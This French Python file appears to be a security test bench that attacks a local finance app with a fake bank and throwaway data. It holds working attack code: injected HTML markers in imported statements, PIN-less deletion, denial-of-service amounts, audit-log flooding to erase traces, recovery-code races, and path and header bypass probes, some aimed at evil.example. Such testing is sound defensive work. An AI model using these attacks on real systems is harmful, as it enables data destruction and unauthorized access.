"""Banc d'attaque n° 3 contre une instance LOCALE (données jetables, fausse banque locale fake_eb.py).

Aucun serveur en ligne, aucune donnée réelle, aucun service tiers : la « banque » est fake_eb.py.
Phases : python banc3.py prep   -> PIN, banque piégée reliée, relevé piégé importé (pour le balayage navigateur)
         python banc3.py attack -> attaques A21-A29 (HTTP)
Chaque attaque affiche RÉUSSIE (la faille existe) ou échouée (l'application résiste), avec la preuve.
"""
import base64
import concurrent.futures as cf
import hashlib
import json
import os
import socket
import sqlite3
import sys
import time
import uuid
from datetime import date
from urllib.parse import parse_qs, unquote, urlparse

import cbor2
import commun
import httpx
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec, rsa

SP = str(commun.travail())
BASE = os.environ.get("OFFENSIF_BASE", f"http://localhost:{commun.PORT_BASE + 2}")
PORT = int(BASE.rsplit(":", 1)[1])
DATA = str(commun.travail("banc3-data"))
AUTH_DB = os.path.join(DATA, "verrou.sqlite")      # verrou : en clair (aucune donnée financière)
VAULT = os.path.join(DATA, "patrimoine.coffre")     # données : chiffrées
STATE_FILE = os.path.join(SP, "banc3-etat.json")
MODE_FILE = str(commun.mode_file())
PIN, PIN2 = "482915", "385027"
TTL = 3                                   # PATRIMOINE_CONFIRM_TTL de l'instance de test
results = []


def report(code, name, succeeded, proof):
    results.append((code, name, succeeded, proof))
    print(f"{'RÉUSSIE ' if succeeded else 'échouée '} {code} {name}\n          preuve : {proof}", flush=True)


def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


class Robust(httpx.Client):
    def request(self, *a, **k):
        try:
            return super().request(*a, **k)
        except (httpx.ReadError, httpx.RemoteProtocolError):
            return super().request(*a, **k)


http = Robust(base_url=BASE, timeout=60)


def auth(token):
    return {"Authorization": f"Bearer {token}"}


def unlock(pin):
    r = http.post("/api/verrou/pin", json={"pin": pin})
    return r.json().get("token") if r.status_code == 200 else None


def confirm(token, pin):
    return http.post("/api/verrou/confirmer", json={"pin": pin}, headers=auth(token)).status_code == 200


def call(method, path, token, pin=None, headers=None, **kw):
    """Requête de l'utilisateur légitime : s'il faut confirmer, il retape son PIN puis recommence."""
    h = auth(token) | (headers or {})
    r = http.request(method, path, headers=h, **kw)
    if pin and r.status_code == 403 and isinstance(r.json(), dict) and r.json().get("confirm"):
        confirm(token, pin)
        r = http.request(method, path, headers=h, **kw)
    return r


def stale_session(pin):
    """Session ouverte depuis plus que la fenêtre de confirmation : l'ordinateur laissé déverrouillé."""
    tok = unlock(pin)
    time.sleep(TTL + 1.5)
    return tok


def db():
    """Vérité terrain sans passer par l'API : le coffre du disque, déchiffré avec le PIN (l'utilisateur légitime)."""
    from patrimoine import coffre, verrou
    time.sleep(2.5)                       # le serveur enregistre en fin de requête, et au plus tard toutes les 2 s
    with auth_db() as a:
        slot = a.execute("SELECT pin_slot FROM auth_lock").fetchone()[0]
    key = verrou.open_slot(slot, PIN)
    plain = bytearray(coffre.unseal(key, open(VAULT, "rb").read()))
    plain[18:20] = b"\x01\x01"
    con = sqlite3.connect(":memory:")
    con.deserialize(bytes(plain))
    con.row_factory = sqlite3.Row
    return con


def auth_db():
    con = sqlite3.connect(f"file:{AUTH_DB}?mode=ro", uri=True)
    con.row_factory = sqlite3.Row
    return con


def count(table):
    with db() as con:
        return con.execute(f"SELECT COUNT(*) FROM {table}").fetchone()[0]


def csv_b64(lines):
    return base64.b64encode(("\n".join(lines) + "\n").encode("utf-8")).decode()


def import_csv(token, pin, filename, lines, account_name=None, account_id=None):
    body = {"filename": filename, "content": csv_b64(lines)}
    prev = call("POST", "/api/import/preview", token, pin, json=body)
    if prev.status_code != 200:
        return prev
    body["mapping"] = prev.json()["mapping"]
    if account_id:
        body["account_id"] = account_id
    else:
        body["new_account"] = {"name": account_name or "Compte importé", "institution": "Banque", "type": "courant"}
    return call("POST", "/api/import/commit", token, pin, json=body)


PAGES = ["/api/meta", "/api/overview", "/api/spending", "/api/investments", "/api/goals", "/api/accounts",
         "/api/transactions?limit=1000", "/api/banques"]


def broken_pages(token):
    out = []
    for p in PAGES:
        r = http.get(p, headers=auth(token))
        if r.status_code >= 500:
            out.append(f"{p} → {r.status_code}")
    return out


# =========================================================================== phase « prep »
def prep():
    setup = http.post("/api/verrou/creer", json={"pin": PIN, "confirmation": PIN}).json()
    user, recovery = setup["token"], setup["recovery_code"]

    # banque « piégée » (locale) : clé et identifiant jetables générés ici
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pem = key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8,
                            serialization.NoEncryption()).decode()
    r = call("POST", "/api/banques/config", user, PIN,
             json={"app_id": str(uuid.uuid4()), "private_key": pem, "redirect_url": f"{BASE}/api/banques/retour"})
    print("[prep] configuration bancaire :", r.status_code, r.json().get("ok"))
    r = call("POST", "/api/banques/connexion", user, PIN, json={"name": "Banque piégée", "country": "FR"})
    state = parse_qs(urlparse(r.json()["url"]).query)["state"][0]
    r = http.get("/api/banques/retour", params={"code": "code-ok", "state": state}, follow_redirects=False)
    frag = parse_qs(urlparse(r.headers["location"]).fragment.split("?", 1)[1])
    if "banque" in frag:                       # ancienne version : numéro du lien dans l'adresse
        link_id = int(frag["banque"][0])
    else:                                      # version corrigée : numéro à usage unique, résultat lu sur le serveur
        link_id = call("GET", f"/api/banques/retour/{frag['retour'][0]}", user, PIN).json()["link_id"]
    r = call("POST", "/api/banques/comptes", user, PIN,
             json={"link_id": link_id, "accounts": [{"uid": "u1", "account_id": "new"}, {"uid": "u2", "account_id": "new"}]})
    print("[prep] banque reliée et synchronisée :", r.status_code, r.json().get("added"), "opérations")

    # relevé CSV piégé : en-têtes, libellés et nom de fichier
    from fake_eb import PAYLOADS  # noqa: E402  (mêmes charges que la fausse banque)
    lines = ['Date;Libellé <i data-pwn="30">;Montant " data-pwn="31"']
    for i, p in enumerate(PAYLOADS):
        lines.append(f"{date.today().replace(day=1).isoformat()};VIR {p.replace(';', ',')};-{i + 1},00")
    r = import_csv(user, PIN, 'releve <i data-pwn="32">.csv', lines, account_name='Compte <i data-pwn="33"> "x')
    print("[prep] relevé piégé importé :", r.status_code)
    # une règle et un objectif aux noms piégés
    call("POST", "/api/rules", user, PIN, json={"pattern": 'MOT <i data-pwn="34">', "category": "courses", "apply": True})
    call("POST", "/api/goals", user, PIN, json={"name": 'Objectif <i data-pwn="35">', "target": 1000})
    with open(STATE_FILE, "w") as f:
        json.dump({"recovery": recovery, "link_id": link_id}, f)
    with open(os.path.join(SP, "releve-piege.csv"), "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")


# =========================================================================== phase « attack »
def a21():
    """« Effacer la démo » / « Charger la démo » sur des données saisies à la main, sans retaper le PIN."""
    owner = unlock(PIN)
    call("POST", "/api/wipe", owner, PIN, json={"confirm": "EFFACER"})
    acc = call("POST", "/api/accounts", owner, PIN, json={"name": "Livret perso", "type": "epargne", "balance": 12345}).json()["id"]
    inv = call("POST", "/api/accounts", owner, PIN, json={"name": "PEA perso", "type": "investissement"}).json()["id"]
    call("POST", "/api/holdings", owner, PIN, json={"account_id": inv, "name": "ETF Monde", "quantity": 10, "unit_price": 100})
    call("POST", "/api/goals", owner, PIN, json={"name": "Apport", "target": 30000})
    call("POST", "/api/transactions", owner, PIN, json={"account_id": acc, "date": date.today().isoformat(),
                                                         "label": "Versement perso", "amount": 50})
    before = (count("accounts"), count("holdings"), count("goals"), count("transactions"))
    intruder = stale_session(PIN)
    r = http.post("/api/demo/effacer", headers=auth(intruder))
    after = (count("accounts"), count("holdings"), count("goals"), count("transactions"))
    report("A21a", "« Effacer la démo » efface les comptes saisis à la main sans PIN", r.status_code == 200 and after[0] == 0,
           f"HTTP {r.status_code} {r.text[:90]} ; comptes/lignes/objectifs/opérations {before} → {after}")
    # même chose par « Charger la démo », qui remplace tout
    acc = call("POST", "/api/accounts", owner, PIN, json={"name": "Livret perso", "type": "epargne", "balance": 12345}).json()
    intruder = stale_session(PIN)
    r = http.post("/api/demo", json={}, headers=auth(intruder))
    names = [a["name"] for a in http.get("/api/meta", headers=auth(owner)).json()["accounts"]]
    report("A21b", "« Charger la démo » remplace les données saisies à la main sans PIN",
           r.status_code == 200 and "Livret perso" not in names, f"HTTP {r.status_code} {r.text[:90]} ; comptes : {names[:4]}")


def a22():
    """Supprimer un compte et toutes ses opérations sans retaper le PIN."""
    owner = unlock(PIN)
    lines = ["Date;Libellé;Montant"] + [f"2026-{m:02d}-15;SALAIRE;2500,00" for m in range(1, 12)]
    r = import_csv(owner, PIN, "historique.csv", lines, account_name="Compte historique")
    acc_id = r.json().get("account_id") if r.status_code == 200 else None
    if not acc_id:
        acc_id = [a for a in http.get("/api/meta", headers=auth(owner)).json()["accounts"] if a["name"] == "Compte historique"][0]["id"]
    with db() as con:
        n = con.execute("SELECT COUNT(*) FROM transactions WHERE account_id = ?", (acc_id,)).fetchone()[0]
    intruder = stale_session(PIN)
    r = http.delete(f"/api/accounts/{acc_id}", headers=auth(intruder))
    with db() as con:
        left = con.execute("SELECT COUNT(*) FROM transactions WHERE account_id = ?", (acc_id,)).fetchone()[0]
    report("A22", "supprimer un compte et son historique sans PIN", r.status_code == 200 and left == 0,
           f"HTTP {r.status_code} {r.text[:80]} ; opérations du compte {n} → {left}")


def a23():
    """Un autre site fait afficher le texte de son choix dans l'application (retour de la banque)."""
    spoof = "Compte suspendu : appelez le 01 23 45 67 89 pour le réactiver"
    r = http.get("/api/banques/retour", params={"error": "access_denied", "error_description": spoof},
                 headers={"Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "document"},
                 follow_redirects=False)
    loc = unquote(r.headers.get("location", ""))
    report("A23", "texte imposé par un autre site via l'adresse de retour de la banque", spoof in loc,
           f"HTTP {r.status_code} → Location {loc[:120]}")


def a24():
    """Relevé piégé : deux montants énormes rendent l'application inutilisable (déni de service durable)."""
    owner = unlock(PIN)
    lines = ["Date;Libellé;Montant", "2026-11-02;VIR GEANT 1;90000000000000000,00", "2026-11-03;VIR GEANT 2;90000000000000000,00"]
    r = import_csv(owner, PIN, "releve-geant.csv", lines, account_name="Compte géant")
    broken = broken_pages(owner)
    report("A24a", "relevé piégé (montants de 17 chiffres) : pages en erreur ensuite", bool(broken),
           f"import HTTP {r.status_code} {r.text[:80]} ; pages cassées : {broken or 'aucune'}")
    lines = ["Date;Libellé;Montant", "2026-11-04;VIR 40 CHIFFRES;" + "9" * 37 + ",00"]
    r = import_csv(owner, PIN, "releve-40.csv", lines, account_name="Compte 40")
    report("A24b", "relevé piégé (montant de 40 chiffres) : erreur interne", r.status_code >= 500,
           f"import HTTP {r.status_code} {r.text[:120]}")
    # remise en état pour la suite
    for a in http.get("/api/meta", headers=auth(owner)).json()["accounts"]:
        if a["name"] in ("Compte géant", "Compte 40"):
            call("DELETE", f"/api/accounts/{a['id']}", owner, PIN)


def a25():
    """Sauvegarde piégée (Infinity, NaN, entiers géants) restaurée par l'utilisateur trompé."""
    owner = unlock(PIN)
    backup = call("GET", "/api/export", owner, PIN).json()
    tables = backup["tables"]
    acc = tables["accounts"][0]["id"] if tables["accounts"] else None
    if acc is None:
        report("A25", "sauvegarde piégée", False, "pas de compte dans la sauvegarde")
        return
    tables["transactions"].append({"account_id": acc, "date": "2026-11-05", "label": "PIEGE", "amount_cents": 9 * 10**18,
                                   "category": "courses", "category_source": "manuel", "dedupe_key": "piege1", "created_at": "2026-11-05"})
    tables["transactions"].append({"account_id": acc, "date": "2026-11-06", "label": "PIEGE2", "amount_cents": 9 * 10**18,
                                   "category": "courses", "category_source": "manuel", "dedupe_key": "piege2", "created_at": "2026-11-06"})
    raw = json.dumps(backup)
    # Infinity / NaN : refusés par le JSON standard mais acceptés par le lecteur JSON de Python
    tables_inf = json.loads(raw)
    tables_inf["tables"]["holdings"] = [{"account_id": acc, "name": "INF", "asset_class": "actions", "quantity": 1.0,
                                         "unit_price": 1.0, "value_cents": 100, "fees_pct": 0.0, "updated_at": "2026-11-01"}]
    raw_inf = json.dumps(tables_inf).replace('"quantity": 1.0', '"quantity": Infinity').replace('"unit_price": 1.0', '"unit_price": NaN')
    out = []
    for name, payload in (("entiers géants", raw), ("Infinity/NaN", raw_inf)):
        r = call("POST", "/api/restore", owner, PIN, content=payload, headers={"Content-Type": "application/json"})
        broken = broken_pages(owner)
        out.append((name, r.status_code, broken))
        call("POST", "/api/restore", owner, PIN, content=json.dumps(backup).encode(), headers={"Content-Type": "application/json"})
    report("A25", "sauvegarde piégée : application cassée après restauration", any(b for _, _, b in out),
           " ; ".join(f"{n} : restauration HTTP {s}, pages cassées {b or 'aucune'}" for n, s, b in out))


def a26():
    """Données bancaires tierces défaillantes (montants 1e400, NaN, Infinity, 17 chiffres) : la synchronisation plante."""
    owner = unlock(PIN)
    st = json.load(open(STATE_FILE))
    open(MODE_FILE, "w").write("montants")
    try:
        r = call("POST", "/api/banques/synchroniser", owner, PIN, json={"link_id": st["link_id"]})
        r2 = call("POST", "/api/banques/synchroniser", owner, PIN, json={})
        broken = broken_pages(owner)
        with db() as con:
            rows = con.execute("SELECT label, amount_cents FROM transactions WHERE label LIKE 'MONTANT PIEGE%' "
                               "OR label LIKE 'OPERATION NORMALE%'").fetchall()
            link = con.execute("SELECT status, last_error FROM bank_links WHERE id = ?", (st["link_id"],)).fetchone()
    finally:
        open(MODE_FILE, "w").write("xss")
    absurd = [f"{x['label'][14:]}={x['amount_cents']}" for x in rows if abs(x["amount_cents"]) > 10**14]
    report("A26", "montants bancaires absurdes : synchro en erreur interne ou valeurs aberrantes enregistrées",
           r.status_code >= 500 or r2.status_code >= 500 or bool(broken) or bool(absurd),
           f"synchro du lien HTTP {r.status_code} {r.text[:70]} ; synchro générale HTTP {r2.status_code} ; "
           f"opérations enregistrées {len(rows)} dont aberrantes {absurd or 'aucune'} ; lien {dict(link) if link else None}")


class SoftKey:
    def __init__(self):
        self.key = ec.generate_private_key(ec.SECP256R1())
        self.cred_id = os.urandom(32)
        self.count = 0

    def register(self, opts, origin):
        n = self.key.public_key().public_numbers()
        cose = cbor2.dumps({1: 2, 3: -7, -1: 1, -2: n.x.to_bytes(32, "big"), -3: n.y.to_bytes(32, "big")})
        cdj = json.dumps({"type": "webauthn.create", "challenge": opts["challenge"], "origin": origin}).encode()
        auth_data = (hashlib.sha256(b"localhost").digest() + bytes([0x45]) + (0).to_bytes(4, "big") + bytes(16)
                     + len(self.cred_id).to_bytes(2, "big") + self.cred_id + cose)
        att = cbor2.dumps({"fmt": "none", "attStmt": {}, "authData": auth_data})
        return {"id": b64u(self.cred_id), "rawId": b64u(self.cred_id), "type": "public-key",
                "response": {"clientDataJSON": b64u(cdj), "attestationObject": b64u(att)}}


def a27():
    """Effacer ses traces : un programme local, sans code, noie le journal de sécurité sous des échecs biométriques."""
    owner = unlock(PIN)
    origin = f"http://localhost:{PORT}"
    k = SoftKey()
    opts = call("POST", "/api/verrou/biometrie/inscription/options", owner, PIN).json()
    call("POST", "/api/verrou/biometrie/inscription", owner, PIN, json={"credential": k.register(opts, origin), "attachment": "platform"})
    # traces à effacer : un export et des essais de PIN ratés
    call("GET", "/api/export", owner, PIN)
    for _ in range(3):
        http.post("/api/verrou/pin", json={"pin": "000000"})
    unlock(PIN)
    with auth_db() as con:
        marks = con.execute("SELECT COUNT(*) FROM auth_events WHERE event IN ('export', 'pin_echec')").fetchone()[0]
    t0 = time.time()
    fake = b64u(os.urandom(32))
    for i in range(1100):
        o = http.post("/api/verrou/biometrie/options", headers={"Host": f"localhost:{PORT}"}).json()
        cdj = json.dumps({"type": "webauthn.get", "challenge": o["challenge"], "origin": origin}).encode()
        http.post("/api/verrou/biometrie/verifier", json={"credential": {
            "id": fake, "rawId": fake, "type": "public-key", "response": {
                "clientDataJSON": b64u(cdj), "authenticatorData": b64u(b"x" * 37), "signature": b64u(b"x")}}})
    with auth_db() as con:
        left = con.execute("SELECT COUNT(*) FROM auth_events WHERE event IN ('export', 'pin_echec')").fetchone()[0]
        total = con.execute("SELECT COUNT(*) FROM auth_events").fetchone()[0]
    report("A27", "saturation du journal sans déverrouiller : traces d'export et d'essais de PIN effacées", left < marks,
           f"traces avant {marks} → après {left} ({total} lignes au journal, 2 200 requêtes en {time.time() - t0:.0f} s)")


def a28():
    """Code de secours à usage unique : rafale de 8 requêtes simultanées avec le bon code."""
    st = json.load(open(STATE_FILE))
    with cf.ThreadPoolExecutor(8) as ex:
        codes = list(ex.map(lambda _: http.post("/api/verrou/secours", json={"code": st["recovery"]}).status_code, range(8)))
    ok = codes.count(200)
    report("A28", "code de secours rejoué en rafale (course)", ok > 1, f"réponses {sorted(codes)} : {ok} ouverture(s)")


def a29():
    """Astuces de chemin, de protocole et d'en-têtes pour atteindre des données sans déverrouiller."""
    hits = []
    for path in ["//api/export", "/api//export", "/api/export/", "/api/%65xport", "/API/export", "/api/export;x",
                 "/api/export%00", "/static/../api/export", "/static/%2e%2e/api/export", "/api/./export",
                 "/api/verrou/../export", "/api/overview?month=2026-11", "/api/verrou/journal/", "/api/verrou/%6aournal"]:
        r = http.get(path)
        if r.status_code == 200 and ("tables" in r.text or "[" == r.text[:1] or "net_worth" in r.text):
            hits.append(f"{path} → 200")
    # en-têtes de proxy, de réécriture et de méthode
    for h in ({"X-Original-URL": "/api/export"}, {"X-Rewrite-URL": "/api/export"}, {"X-HTTP-Method-Override": "GET"},
              {"X-Forwarded-For": "127.0.0.1"}, {"Authorization": "Bearer"}, {"Authorization": "Bearer null"},
              {"Authorization": "Basic YTpi"}, {"Authorization": "bearer  " + "A" * 43}):
        r = http.get("/api/export", headers=h)
        if r.status_code == 200:
            hits.append(f"{h} → 200")
    # websocket, HTTP/1.0 sans Host, URL absolue vers un autre hôte
    raw = []
    # clé d'exemple WebSocket (RFC 6455), calculée et non écrite en clair pour ne pas ressembler à un secret
    ws = (b"GET /api/export HTTP/1.1\r\nHost: localhost\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n"
          b"Sec-WebSocket-Key: " + base64.b64encode(b"the sample nonce") + b"\r\nSec-WebSocket-Version: 13\r\n\r\n")
    for req in (ws,
                b"GET /api/export HTTP/1.0\r\n\r\n",
                b"GET /api/export HTTP/1.1\r\nHost: localhost:8519\r\nAuthorization: Bearer \r\nConnection: close\r\n\r\n",
                b"GET http://evil.example/api/export HTTP/1.1\r\nHost: localhost:8519\r\nConnection: close\r\n\r\n",
                b"GET /api/export HTTP/1.1\r\nHost: evil.example\r\nConnection: close\r\n\r\n"):
        s = socket.create_connection(("127.0.0.1", PORT), timeout=5)
        s.sendall(req)
        try:
            data = s.recv(4096)
        except socket.timeout:
            data = b""
        s.close()
        status = data.split(b"\r\n", 1)[0].decode(errors="replace")
        raw.append(status)
        if b" 200 " in data[:20] or b" 101 " in data[:20]:
            hits.append(f"{req[:40]!r} → {status}")
    report("A29", "astuces de chemin, d'en-têtes et de protocole", bool(hits), f"{hits or 'aucune donnée obtenue'} ; brut : {raw}")


if __name__ == "__main__":
    phase = sys.argv[1] if len(sys.argv) > 1 else "attack"
    if phase == "prep":
        prep()
        sys.exit(0)
    only = sys.argv[2:] or ["a23", "a29", "a26", "a21", "a22", "a24", "a25", "a27", "a28"]
    for name in only:
        try:
            globals()[name]()
        except Exception as exc:  # une attaque qui plante ne doit pas arrêter le banc
            report(name.upper(), "erreur du banc", False, f"{exc.__class__.__name__}: {exc}")
    print(f"\n{sum(1 for r in results if r[2])} attaque(s) réussie(s) sur {len(results)}")
    with open(os.path.join(SP, "banc3-resultats.json"), "w") as f:
        json.dump(results, f, ensure_ascii=False, indent=1)
